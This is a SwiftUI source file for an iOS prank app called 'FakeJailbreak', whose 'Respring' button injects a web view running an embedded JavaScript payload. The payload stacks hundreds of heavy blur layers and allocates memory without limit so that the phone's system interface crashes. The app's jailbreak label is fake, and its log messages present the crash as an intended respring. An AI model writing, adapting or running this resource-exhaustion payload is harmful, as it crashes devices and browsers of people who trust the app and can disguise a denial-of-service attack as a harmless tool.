import SwiftUI
import UIKit
import WebKit

@main
struct FakeJailbreakApp: App {
    var body: some Scene {
        WindowGroup {
            ContentView()
        }
    }
}

struct ContentView: View {

    // MARK: - Settings

    @AppStorage("accentColor") private var accentColor = "Orange"
    @State private var showSettings = false

    // MARK: - Console

    @State private var logs: [String] = [
        "[INFO] FakeJailbreak initialized.",
        "[INFO] Ready."
    ]

    // MARK: - Accent Color

    private var tint: Color {
        switch accentColor {
        case "Blue": return .blue
        case "Purple": return .purple
        case "Red": return .red
        case "Green": return .green
        case "Pink": return .pink
        default: return .orange
        }
    }

    var body: some View {
        NavigationStack {
            List {

                // MARK: - Console Section

                Section("Console") {
                    ScrollView {
                        VStack(alignment: .leading, spacing: 6) {
                            ForEach(logs.indices, id: \.self) { index in
                                Text(logs[index])
                                    .font(.system(size: 12, design: .monospaced))
                                    .frame(maxWidth: .infinity, alignment: .leading)
                            }
                        }
                    }
                    .frame(height: 180)
                }

                // MARK: - Actions Section

                Section("Actions") {
                    Button {
                        respringAction()
                    } label: {
                        Label("Respring", systemImage: "arrow.clockwise")
                    }
                    .tint(tint)
                }
            }
            .navigationTitle("FakeJailbreak")
            .toolbar {
                ToolbarItem(placement: .topBarTrailing) {
                    Button {
                        showSettings = true
                    } label: {
                        Image(systemName: "gearshape")
                    }
                }
            }
            .sheet(isPresented: $showSettings) {
                settingsView
            }
        }
        .tint(tint)
    }

    // MARK: - RESPRING BUTTON FUNCTION

    private func respringAction() {
        addLog("[INFO] Respring triggered.")

        guard let window = UIApplication.shared.connectedScenes
            .compactMap({ $0 as? UIWindowScene })
            .flatMap({ $0.windows })
            .first(where: { $0.isKeyWindow }) else {
            addLog("[ERROR] No key window found.")
            return
        }

        let webView = WKWebView(frame: window.bounds)
        webView.isOpaque = false
        webView.backgroundColor = .black
        webView.scrollView.isScrollEnabled = false
        webView.autoresizingMask = [.flexibleWidth, .flexibleHeight]
        window.addSubview(webView)

        // Payload JS direct (sans iframe) : 500 couches floues + pression mémoire
        let js = """
        for (let i = 0; i < 500; i++) {
            let d = document.createElement('div');
            d.style.cssText = 'position:fixed;top:0;left:0;width:100vw;height:100vh;backdrop-filter:blur(100px);-webkit-backdrop-filter:blur(100px);transform:translate3d(100000px,100000px,' + i + 'px) rotateY(90deg);opacity:0.99;';
            document.body.appendChild(d);
        }
        setInterval(function() {
            let x = new Uint8Array(1024 * 1024 * 20);
            crypto.getRandomValues(x);
        }, 0);
        """

        let html = """
        <!DOCTYPE html>
        <html>
        <head><meta name="viewport" content="width=device-width,initial-scale=1"></head>
        <body style="margin:0;background:#000;overflow:hidden;">
        <script>\(js)</script>
        </body>
        </html>
        """

        webView.loadHTMLString(html, baseURL: nil)
        addLog("[INFO] Payload loaded — device should respring shortly.")
    }

    // MARK: - Console Helper

    private func addLog(_ message: String) {
        logs.append(message)
    }

    // MARK: - Settings Popup

    private var settingsView: some View {
        NavigationStack {
            Form {
                Section("Appearance") {
                    Picker("Accent Color", selection: $accentColor) {
                        ForEach(
                            ["Orange", "Blue", "Purple", "Red", "Green", "Pink"],
                            id: \.self
                        ) { color in
                            Text(color)
                        }
                    }
                }

                Section("About") {
                    LabeledContent("Version", value: "1.0")
                    LabeledContent("Application", value: "FakeJailbreak")
                }
            }
            .navigationTitle("Settings")
            .navigationBarTitleDisplayMode(.inline)
        }
        .preferredColorScheme(.dark)
        .presentationDetents([.medium, .large])
    }
}
